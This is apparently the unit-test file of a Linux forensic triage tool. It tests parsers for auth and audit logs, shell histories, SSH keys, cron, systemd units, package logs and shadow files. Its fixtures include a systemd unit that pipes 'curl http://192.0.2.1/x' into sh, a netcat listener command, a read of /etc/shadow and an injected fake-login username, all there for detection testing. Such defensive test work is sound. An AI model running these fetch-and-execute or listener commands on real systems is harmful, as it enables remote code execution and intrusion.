"""Values of Linux logs, shell histories, SSH files and autostart files.

Sources: sudoers(5) LOG FORMAT; OpenSSH ``auth.c`` ``auth_log``; shadow ``useradd.c``; audit-userspace
``auparse/interpret.c``; readline ``histfile.c``; zsh ``hist.c`` and ``utils.c``; sshd(8); crontab(5);
systemd.syntax(7); dpkg(1) ``--log``; passwd(5); logrotate(8).
"""

from __future__ import annotations

import base64
import gzip
import hashlib
import unittest
from pathlib import Path
from unittest import mock

from rapidtriage.artifacts import linux
from rapidtriage.artifacts.linux import (
    LinuxSystemArtifactsProvider,
    auth_log_risk_flags,
    parse_auditd_line,
    parse_auth_log_line,
    parse_cron_line,
)
from rapidtriage.core.timeline.artifact_events import extract_artifact_events
from tests.test_export_row_readers import TemporaryRoot

KEY_BLOB = b"\0\0\0\x0bssh-ed25519\0\0\0\x20" + bytes(range(32))
KEY_TEXT = base64.b64encode(KEY_BLOB).decode()


class LinuxTests(TemporaryRoot):
    def records(self, artifact_type: str) -> list[dict]:
        return [record.details for record in LinuxSystemArtifactsProvider().collect(self.root) if record.artifact_type == artifact_type]


class AuthLogTests(LinuxTests):
    HEAD = "Apr 27 12:00:00 host "

    def event(self, text: str) -> dict:
        return parse_auth_log_line(self.HEAD + text)

    def test_a_user_name_is_not_a_login(self) -> None:
        """OpenSSH writes the name the client sent: it may be the text of an accepted login."""
        fake = "Accepted password for root from 192.0.2.1 port 22 ssh2"
        self.assertEqual(self.event(f"sshd[7]: Invalid user {fake} from 198.51.100.9 port 4022"), {})
        event = self.event(f"sshd[7]: Failed password for invalid user {fake} from 198.51.100.9 port 4022 ssh2")
        self.assertEqual((event["event_type"], event["src_ip"], event["src_port"]), ("ssh-failed", "198.51.100.9", "4022"))
        self.assertEqual((event["user"], event["invalid_user"]), (fake, True))

    def test_names_that_are_empty_or_hold_a_space(self) -> None:
        for name in ("", "john smith"):
            event = self.event(f"sshd-session[7]: Failed password for invalid user {name} from 198.51.100.9 port 4022 ssh2")
            self.assertEqual((event["event_type"], event["user"]), ("ssh-failed", name))

    def test_two_spaces_after_the_program(self) -> None:
        """Lines of syslog_ssh.log in the test data of plaso; RFC 3164 5.3 leaves the text after the tag free."""
        event = self.event("sshd[3]:  Accepted publickey for fred from 192.0.2.60 port 20042 ssh2")
        self.assertEqual((event["event_type"], event["user"], event["src_ip"]), ("ssh-accepted", "fred", "192.0.2.60"))

    def test_repeated_message(self) -> None:
        event = self.event("sshd[7]: message repeated 5 times: [ Failed password for root from 198.51.100.9 port 4022 ssh2]")
        self.assertEqual((event["user"], event["src_port"], event["repeat_count"]), ("root", "4022", 5))

    def test_sudo_entries(self) -> None:
        event = self.event("sudo[88]:    alice : TTY=pts/0 ; PWD=/srv/a b ; USER=root ; COMMAND=/usr/bin/tee /etc/x")
        self.assertEqual(
            [event[key] for key in ("event_type", "user", "run_as", "cwd", "command", "pid")],
            ["sudo-command", "alice", "root", "/srv/a b", "/usr/bin/tee /etc/x", "88"],
        )
        for reason in ("3 incorrect password attempts", "command not allowed", "user NOT in sudoers"):
            event = self.event(f"sudo:    alice : {reason} ; TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/tmp/x.sh")
            self.assertEqual((event["event_type"], event["denied_reason"], event["command"]), ("sudo-denied", reason, "/tmp/x.sh"))
            self.assertEqual(auth_log_risk_flags(event), ["sudo-denied"])

    def test_a_new_group_is_no_new_account(self) -> None:
        self.assertEqual(self.event("useradd[9]: new group: name=bob, GID=1001"), {})
        event = self.event("useradd[9]: new user: name=bob, UID=1001, GID=1001, home=/home/bob, shell=/bin/bash, from=none")
        self.assertEqual((event["event_type"], event["user"]), ("user-added", "bob"))

    def test_cron_command_of_cronie(self) -> None:
        event = self.event("CROND[205]: (backup) CMD (/opt/b.sh (daily))")
        self.assertEqual((event["user"], event["command"]), ("backup", "/opt/b.sh (daily)"))

    def test_rfc_3339_time_is_an_event_time(self) -> None:
        self.write("var/log/auth.log", "2024-04-01T01:02:03.250000+09:00 host sshd[7]: Accepted publickey for kim from 192.0.2.7 port 50000 ssh2\n")
        [row] = self.records("linux-auth-log-event")
        self.assertEqual(row["timestamp"], "2024-03-31T16:02:03.250000+00:00")
        self.assertEqual(row["timestamp_hint"], "2024-04-01T01:02:03.250000+09:00")
        artifact = {"artifact_type": "linux-auth-log-event", "path": "auth.log", "details": row}
        [event] = extract_artifact_events({"kind": "linux-system", "artifacts": [artifact]}, self.root)
        self.assertEqual(event["timestamp"], "2024-03-31T16:02:03.250000+00:00")

    def test_utc_overflow_preserves_the_auth_event_and_following_lines(self) -> None:
        stamps = ["0001-01-01T00:00:00+14:00", "9999-12-31T23:59:59-03:00", "2024-05-01T09:00:00+09:00"]
        self.write("var/log/auth.log", "".join(f"{stamp} host CROND[7]: (test) CMD (sample)\n" for stamp in stamps))
        rows = self.records("linux-auth-log-event")
        self.assertEqual([row["timestamp_hint"] for row in rows], stamps)
        self.assertEqual([row["timestamp"] for row in rows], ["", "", "2024-05-01T00:00:00+00:00"])

    def test_a_year_change_inside_a_log_is_told(self) -> None:
        """RFC 3164: the time has no year; December before January belongs to the year before. A Dec 31 line written
        late after a Jan 1 line is of the old year, not a second year change."""
        login = "host sshd[7]: Accepted password for kim from 192.0.2.7 port 50000 ssh2"
        self.write("var/log/auth.log", "".join(f"{day} 10:00:00 {login}\n" for day in ("Nov 30", "Dec 31", "Jan  1", "Dec 31", "Jan  2")))
        rows = self.records("linux-auth-log-event")
        self.assertEqual([row["years_before_last_line"] for row in rows], [1, 1, 0, 1, 0])
        self.assertEqual({row["timestamp"] for row in rows}, {""})

    def test_rotated_and_cut_logs(self) -> None:
        line = self.HEAD + "sshd[7]: Accepted password for {} from 192.0.2.7 port 50000 ssh2\n"
        self.write("var/log/auth.log", "".join(line.format(f"u{number}") for number in range(4)))
        self.write("var/log/auth.log.2.gz", gzip.compress(line.format("old").encode()))
        self.write("var/log/auth.log.3.gz", gzip.compress(line.format("damaged").encode() * 3)[:-9])
        self.write("var/log/auth.log.4.zst", b"\x28\xb5\x2f\xfd")
        self.write("var/log/auth.log.notes", line.format("no"))
        with mock.patch.object(linux, "MAX_LOG_LINES", 3):
            records = list(LinuxSystemArtifactsProvider().collect(self.root))
        users = [record.details["user"] for record in records if record.artifact_type == "linux-auth-log-event"]
        self.assertEqual(users[:4], ["u1", "u2", "u3", "old"])
        self.assertNotIn("no", users)
        errors = {Path(record.path).name: record.details for record in records if record.artifact_type == "collection-error"}
        self.assertEqual(
            {name: details["reason"] for name, details in errors.items()},
            {"auth.log": "read-limit-reached", "auth.log.3.gz": "damaged-compression", "auth.log.4.zst": "unsupported-compression"},
        )
        self.assertEqual((errors["auth.log"]["rows_read"], errors["auth.log"]["first_line_read"]), (3, 2))


class AuditTests(unittest.TestCase):
    HEAD = "msg=audit(1700000000.012:41): "

    def test_hex_strings(self) -> None:
        """The kernel writes a string with a space, a quote or a non-ASCII byte as hex, without quotes."""
        path = "/home/kim/비밀 자료.txt"
        keys = b"a\x01b".hex().upper()
        line = f'type=PATH {self.HEAD}item=0 name={path.encode().hex().upper()} inode=1 key={keys} exe="/usr/bin/cat"'
        row = parse_auditd_line(line)
        self.assertEqual((row["name"], row["key"], row["exe"]), (path, "a, b", "/usr/bin/cat"))
        self.assertEqual(parse_auditd_line(f"type=SYSCALL {self.HEAD}key=(null) comm=6E63206C")["key"], "")

    def test_command_lines(self) -> None:
        line = f'type=EXECVE {self.HEAD}argc=3 a0="sh" a1="-c" a2={b"nc -l 4444".hex().upper()}'
        self.assertEqual(parse_auditd_line(line)["command_line"], "sh -c 'nc -l 4444'")
        split = f'type=EXECVE {self.HEAD}argc=2 a0="cat" a1_len=6 a1[0]="abc" a1[1]="def"'
        self.assertEqual(parse_auditd_line(split)["command_line"], "cat abcdef")
        title = f"type=PROCTITLE {self.HEAD}proctitle=" + b"vi\0/etc/shadow".hex().upper()
        self.assertEqual(parse_auditd_line(title)["command_line"], "vi /etc/shadow")
        self.assertEqual(parse_auditd_line(f"type=SYSCALL {self.HEAD}a0=7ffc a1=0")["command_line"], "")

    def test_user_records(self) -> None:
        line = f"type=USER_LOGIN {self.HEAD}pid=1 uid=0 auid=4294967295 ses=4294967295 msg='op=login acct=\"root\" exe=\"/usr/sbin/sshd\" addr=198.51.100.9 res=failed'"
        row = parse_auditd_line(line + '\x1dUID="root" AUID="unset"')
        self.assertEqual([row[key] for key in ("success", "acct", "addr", "auid", "ses", "uid")], ["no", "root", "198.51.100.9", "unset", "unset", "0"])


class ShellHistoryTests(LinuxTests):
    def history(self, name: str, data: bytes) -> list[tuple]:
        self.write(f"home/kim/{name}", data)
        return [(row["source_offset"], row["command"], row["timestamp"], row["timestamp_line"]) for row in self.records("linux-shell-history")]

    def test_bash_times(self) -> None:
        rows = self.history(".bash_history", b"old\n#1700000000\nwhoami\n#1700000060\nfor i in 1; do\n  id\ndone\n#note\n")
        self.assertEqual(
            rows,
            [
                (1, "old", "", None),
                (3, "whoami", "2023-11-14T22:13:20+00:00", 2),
                (5, "for i in 1; do", "2023-11-14T22:14:20+00:00", 4),
                (6, "id", "", 4),
                (7, "done", "", 4),
                (8, "#note", "", 4),
            ],
        )

    def test_zsh_metafied_text_and_joined_lines(self) -> None:
        """zsh writes the bytes 0x83 to 0xa2 as 0x83 and the byte xor 0x20."""
        text = b": 1700000000:0;cat " + b"".join(bytes([0x83, byte ^ 0x20]) if 0x83 <= byte <= 0xA2 else bytes([byte]) for byte in "비밀.txt".encode())
        self.assertIn(b"\x83", text)
        rows = self.history(".zsh_history", text + b"\n: 1700000060:0;echo a\\\nb\n: 1700000061:0;ls\n")
        self.assertEqual([row[:2] for row in rows], [(1, "cat 비밀.txt"), (2, "echo a\nb"), (4, "ls")])
        self.assertEqual(rows[1][2], "2023-11-14T22:14:20+00:00")

    def test_only_line_feeds_end_a_command(self) -> None:
        self.assertEqual([row[1] for row in self.history(".bash_history", "a\u2028b\x0cc\nd\n".encode())], ["a\u2028b\x0cc", "d"])

    def test_a_denied_home_does_not_stop_the_others(self) -> None:
        for user in ("a", "b", "c"):
            self.write(f"home/{user}/.bash_history", "id\n")
        listed = Path.is_file

        def is_file(path: Path) -> bool:
            if path.name.startswith(".") and path.parent.name == "b":
                raise PermissionError(13, "Permission denied")
            return listed(path)

        with mock.patch.object(Path, "is_file", is_file):
            records = list(LinuxSystemArtifactsProvider().collect(self.root))
        self.assertEqual([record.details["user"] for record in records if record.artifact_type == "linux-shell-history"], ["a", "c"])
        self.assertEqual([Path(record.path).name for record in records if record.artifact_type == "collection-error"], ["b"])


class SshFileTests(LinuxTests):
    def test_keys(self) -> None:
        self.write("etc/cron.d/job", "@daily root /bin/true\n")
        self.write(
            "home/kim/.ssh/authorized_keys",
            f'ssh-ed25519 {KEY_TEXT} kim\'s laptop\ncommand="run ssh-agent",no-pty ssh-ed25519 {KEY_TEXT} b\n',
        )
        rows = self.records("linux-ssh-authorized-key")
        fingerprint = "SHA256:" + base64.b64encode(hashlib.sha256(KEY_BLOB).digest()).decode().rstrip("=")
        self.assertEqual([(row["key_type"], row["key_comment"]) for row in rows], [("ssh-ed25519", "kim's laptop"), ("ssh-ed25519", "b")])
        self.assertEqual({(row["key_sha256"], row["fingerprint_sha256"]) for row in rows}, {(hashlib.sha256(KEY_BLOB).hexdigest(), fingerprint)})
        self.assertEqual(rows[1]["options"], 'command="run ssh-agent",no-pty')
        self.assertEqual(len(self.records("linux-cron-entry")), 1)

    def test_known_host_marker(self) -> None:
        self.write("home/kim/.ssh/known_hosts", f"@revoked *.example ssh-ed25519 {KEY_TEXT}\n")
        [row] = self.records("linux-ssh-known-host")
        self.assertEqual((row["host_pattern"], row["marker"], row["key_type"]), ("*.example", "@revoked", "ssh-ed25519"))


class AutostartTests(LinuxTests):
    def test_cron_lines(self) -> None:
        cases = {
            ("@reboot root /opt/a  --x 1 2 3", True): {"schedule": "@reboot", "user": "root", "command": "/opt/a  --x 1 2 3"},
            ("@daily /opt/b", False): {"schedule": "@daily", "user": "", "command": "/opt/b"},
            ("*/5 * * * *\tkim\tsh -c 'a  b'", True): {"schedule": "*/5 * * * *", "user": "kim", "command": "sh -c 'a  b'"},
            ("PATH = /bin and three more words", True): {},
            ('* * * * * env A=b /opt/c', False): {"schedule": "* * * * *", "user": "", "command": "env A=b /opt/c"},
        }
        for (line, has_user), expected in cases.items():
            self.assertEqual(parse_cron_line(line, has_user_field=has_user), expected, line)

    def test_systemd_unit(self) -> None:
        self.write(
            "etc/systemd/system/a.service",
            "[Service]\n; note\nExecStart=/bin/false\nExecStart=\nExecStart=/bin/sh -c \\\n# comment\n  'curl http://192.0.2.1/x | sh'\n",
        )
        [row] = self.records("linux-systemd-service")
        self.assertEqual([" ".join(command.split()) for command in row["exec_start"]], ["/bin/sh -c 'curl http://192.0.2.1/x | sh'"])
        self.assertEqual(row["risk_flags"], ["local-systemd-unit", "runs-as-root", "suspicious-command-token"])

    def test_a_docker_config_that_is_no_object(self) -> None:
        self.write("var/lib/docker/containers/a/config.v2.json", "[]")
        self.write("var/lib/docker/containers/b/config.v2.json", '{"ID": "b"}')
        self.assertEqual([row.get("container_id") for row in self.records("linux-container-config")], [None, "b"])


class TimelineTests(LinuxTests):
    def test_each_dated_row_gives_one_event(self) -> None:
        """audit msg=audit(epoch) and #epoch are UTC; dpkg ``log.c`` writes local time (localtime_r) without a zone."""
        self.write("var/log/audit/audit.log", "type=SYSCALL msg=audit(1700000000.012:41): uid=1000\n")
        self.write("home/kim/.bash_history", "#1700000000\nid\n")
        self.write("var/log/dpkg.log", "2024-04-27 12:00:00 install demo:amd64 <none> 1.0\n")
        self.write("var/lib/docker/containers/a/config.v2.json", '{"ID": "a", "Created": "2024-04-27T12:00:00Z"}')
        self.write("etc/passwd", "kim:x:1000:1000::/home/kim:/bin/sh\n")
        self.write("etc/shadow", "kim:*:19800:0:99999:7:::\n")
        payload = {
            "kind": "linux-system",
            "artifacts": [
                {"artifact_type": record.artifact_type, "path": record.path, "details": record.details}
                for record in LinuxSystemArtifactsProvider().collect(self.root)
            ],
        }
        events = {(event["timestamp"][:19], event["timezone"], event["timestamp_kind"]) for event in extract_artifact_events(payload, self.root)}
        self.assertEqual(
            events,
            {
                ("2023-11-14T22:13:20", "UTC", "event"),
                ("2023-11-14T22:13:20", "UTC", "run"),
                ("2024-04-27T12:00:00", "local-unknown", "event"),
                ("2024-04-27T12:00:00", "UTC", "created"),
                ("2024-03-18T00:00:00", "UTC", "password-last-set"),
            },
        )


class UnitTests(LinuxTests):
    def test_drop_ins_and_overridden_units(self) -> None:
        """systemd.unit(5): /etc before /usr/lib; drop-ins of every directory, by file name, the higher directory wins."""
        self.write("usr/lib/systemd/system/ssh.service", "[Service]\nExecStart=/usr/sbin/sshd -D\nUser=root\n")
        self.write("usr/lib/systemd/system/ssh.service.d/50-a.conf", "[Service]\nExecStartPost=/bin/vendor\n")
        self.write("etc/systemd/system/ssh.service.d/50-a.conf", "[Service]\nExecStartPost=/tmp/x\n")
        self.write("etc/systemd/system/ssh.service.d/10-b.conf", "[Service]\nExecStart=\nExecStart=/opt/sshd\n")
        self.write("etc/systemd/system/ssh.service.d/readme", "[Service]\nExecStart=/no\n")
        self.write("usr/lib/systemd/system/x.service", "[Service]\nExecStart=/old\n")
        self.write("etc/systemd/system/x.service", "[Service]\nExecStart=/new\n")
        self.write("etc/systemd/system/gone.service.d/a.conf", "[Service]\nExecStartPre=/bin/a\n")
        self.write("home/kim/.config/systemd/user/u.service", "[Service]\nExecStart=/home/kim/u\n")
        rows = {(row["unit_name"], row["exec_start"][0] if row["exec_start"] else ""): row for row in self.records("linux-systemd-service")}
        self.assertEqual(set(rows), {("ssh.service", "/opt/sshd"), ("x.service", "/new"), ("x.service", "/old"), ("gone.service", ""), ("u.service", "/home/kim/u")})
        ssh = rows["ssh.service", "/opt/sshd"]
        self.assertEqual((ssh["exec_start_post"], [Path(path).name for path in ssh["drop_in_files"]]), (["/tmp/x"], ["10-b.conf", "50-a.conf"]))
        self.assertEqual(ssh["risk_flags"], ["local-systemd-unit", "runs-as-root", "user-writable-exec-path"])
        self.assertTrue(Path(rows["x.service", "/old"]["overridden_by"]).as_posix().endswith("/etc/systemd/system/x.service"))
        self.assertEqual((rows["x.service", "/new"]["overridden_by"], rows["gone.service", ""]["unit_file_found"]), ("", False))
        user = rows["u.service", "/home/kim/u"]
        self.assertEqual((user["unit_scope"], user["unit_owner"], user["risk_flags"]), ("user", "kim", ["user-writable-exec-path"]))

    def test_timers(self) -> None:
        """systemd.timer(5): the service of the same name unless Unit= names another; an empty value resets the list."""
        self.write("etc/systemd/system/a.timer", "[Unit]\nDescription=A\n[Timer]\nOnCalendar=daily\nOnCalendar=\nOnBootSec=5min\nOnCalendar=*-*-* 03:00\nPersistent=true\n")
        self.write("etc/systemd/system/a.service", "[Service]\nExecStart=/tmp/a.sh\nUser=kim\n")
        self.write("etc/systemd/system/b.timer", "[Timer]\nOnUnitActiveSec=1h\nUnit=other.service\n")
        first, second = self.records("linux-systemd-timer")
        self.assertEqual((first["schedule"], first["persistent"]), (["OnBootSec=5min", "OnCalendar=*-*-* 03:00"], True))
        self.assertEqual((first["activates"], first["exec_start"], first["user"]), ("a.service", ["/tmp/a.sh"], "kim"))
        self.assertEqual((second["activates"], second["exec_start"]), ("other.service", []))


class PackageTransactionTests(LinuxTests):
    def test_apt_history(self) -> None:
        """apt-pkg dpkgpm.cc: ``name:arch (version[, new version][, automatic])``, local time."""
        self.write(
            "var/log/apt/history.log",
            "\nStart-Date: 2019-07-12  04:08:31\nCommandline: apt-get install nmap\nRequested-By: jxs (1005)\n"
            "Install: nmap:amd64 (7.40-1), liblua:amd64 (5.3-1, automatic)\nUpgrade: vim-common:amd64 (2:8.0-4+deb9u1, 2:8.0-4+deb9u3)\n"
            "Remove: nano:amd64 (2.7)\nError: Sub-process returned an error code (1)\nEnd-Date: 2019-07-12  04:09:00\n",
        )
        rows = self.records("linux-package-event")
        self.assertEqual(
            [(row["source_offset"], row["action"], row["package"], row["version"], row["previous_version"], row["installed_automatically"]) for row in rows],
            [
                (5, "install", "nmap", "7.40-1", "", False),
                (5, "install", "liblua", "5.3-1", "", True),
                (6, "upgrade", "vim-common", "2:8.0-4+deb9u3", "2:8.0-4+deb9u1", False),
                (7, "remove", "nano", "2.7", "", False),
            ],
        )
        self.assertEqual({(row["timestamp"], row["transaction_end"], row["timestamp_timezone"]) for row in rows}, {("2019-07-12T04:08:31", "2019-07-12T04:09:00", "local-unknown")})
        self.assertEqual((rows[0]["command_line"], rows[0]["requested_by"], rows[0]["transaction_error"]), ("apt-get install nmap", "jxs (1005)", "Sub-process returned an error code (1)"))

    def test_rpm_logs(self) -> None:
        self.write(
            "var/log/dnf.rpm.log",
            "2024-05-01T09:00:00+0900 INFO --- logging initialized ---\n2024-05-01T09:00:01+0900 SUBDEBUG Installed: nc-1:7.92-1.fc40.x86_64\n"
            "2024-05-01T00:00:02Z SUBDEBUG Upgraded: python3-libs-3.12.1-1.fc40.noarch\n2024-05-01T09:00:03+0900 SUBDEBUG Erase: tmux-3.4-1.aarch64\n",
        )
        self.write("var/log/yum.log", "Dec 31 23:59:00 Installed: 1:nmap-ncat-6.40-19.el7.x86_64\nJan 01 00:01:00 Erased: wget\n")
        rows = self.records("linux-package-event")
        self.assertEqual(
            [(row["timestamp"], row["action"], row["package"], row["version"], row["architecture"]) for row in rows],
            [
                ("2024-05-01T00:00:01+00:00", "install", "nc", "1:7.92-1.fc40", "x86_64"),
                ("2024-05-01T00:00:02+00:00", "replaced", "python3-libs", "3.12.1-1.fc40", "noarch"),
                ("2024-05-01T00:00:03+00:00", "remove", "tmux", "3.4-1", "aarch64"),
                ("", "install", "nmap-ncat", "1:6.40-19.el7", "x86_64"),
                ("", "remove", "wget", "", ""),
            ],
        )
        self.assertEqual([(row["timestamp_hint"], row["years_before_last_line"]) for row in rows[3:]], [("Dec 31 23:59:00", 1), ("Jan 01 00:01:00", 0)])


class ShadowTests(LinuxTests):
    def test_password_state_without_the_hash(self) -> None:
        """shadow(5): days since 1970-01-01; "!" or "*" before the password means that no password can match."""
        secret = "SECRETSALT$SECRETHASH"
        fields = {
            "kim": (f"$6${secret}", "19800:0:99999:7:30:20000:"), "lee": (f"!$y$j9T${secret}", "0:0:90:7:::"), "sys": ("*", "19000::::::"),
            "old": ("ab.cdEFGHIJkl", "::::::"), "open": ("", "19800::::::"), "nt": (f"$3$${secret}", "::::::"), "np": ("LK", "::::::"),
        }  # fmt: skip
        self.write("etc/passwd", "".join(f"{name}:x:{1000 + index}:1000::/home/{name}:/bin/sh\n" for index, name in enumerate(fields)) + "legacy::5:5::/:/bin/sh\n")
        self.write("etc/shadow", "".join(f"{name}:{password}:{rest}\n" for name, (password, rest) in fields.items()))
        records = list(LinuxSystemArtifactsProvider().collect(self.root))
        rows = {record.details["user"]: record.details for record in records if record.artifact_type == "linux-user-profile"}
        self.assertEqual(
            {name: (row["password_status"], row["password_hash_method"]) for name, row in rows.items()},
            {
                "kim": ("set", "sha512crypt"), "lee": ("locked", "yescrypt"), "sys": ("no-password", ""), "old": ("set", "descrypt"),
                "open": ("empty", ""), "nt": ("set", "nt"), "np": ("no-password", ""), "legacy": ("empty", ""),
            },
        )
        kim, lee = rows["kim"], rows["lee"]
        self.assertEqual((kim["password_last_changed_on"], kim["account_expires_on"], kim["password_max_days"], kim["password_inactive_days"]), ("2024-03-18", "2024-10-04", 99999, 30))
        self.assertEqual((lee["password_last_changed_on"], lee["password_change_required"], lee["shadow_source_line"]), ("", True, 2))
        self.assertIn("login-without-password", rows["open"]["risk_flags"])
        self.assertNotIn("SECRET", str([record.details for record in records]))


class AccountAndPackageTests(LinuxTests):
    def test_a_system_account_that_can_log_on_is_listed(self) -> None:
        self.write(
            "etc/passwd",
            "root:x:0:0::/root:/bin/bash\ngames:x:0:60::/usr/games:/usr/sbin/nologin\nmail:x:8:8::/var/mail:/bin/bash\n"
            "news:x:9:9::/:/usr/sbin/nologin\nsync:x:4:65534::/bin:/bin/sync\nkim:x:1000:1000::/home/kim:\n",
        )
        rows = {row["user"]: row["risk_flags"] for row in self.records("linux-user-profile")}
        self.assertEqual(
            rows,
            {"root": ["uid-zero-account", "interactive-shell"], "games": ["uid-zero-account"], "mail": ["interactive-shell"], "kim": ["interactive-shell"]},
        )

    def test_package_log_versions(self) -> None:
        self.write("var/log/dpkg.log", "2024-04-27 12:00:00 upgrade demo:amd64 1.0 2.0\n2024-04-27 12:00:01 status installed demo:amd64 2.0\n2024-04-27 12:00:04 remove demo:amd64 2.0 <none>\n")
        rows = self.records("linux-package-event")
        self.assertEqual([row["version"] for row in rows], ["2.0", "2.0", "2.0"])
        self.assertEqual({row["timestamp_timezone"] for row in rows}, {"local-unknown"})

    def test_a_long_package_list_is_whole(self) -> None:
        text = "".join(f"Package: p{number}\nStatus: install ok installed\nConffiles:\n /etc/a: b\nVersion: 1\n\n" for number in range(4_000))
        self.write("var/lib/dpkg/status", text)
        self.assertEqual(len(self.records("linux-package")), 4_000)


if __name__ == "__main__":
    unittest.main()
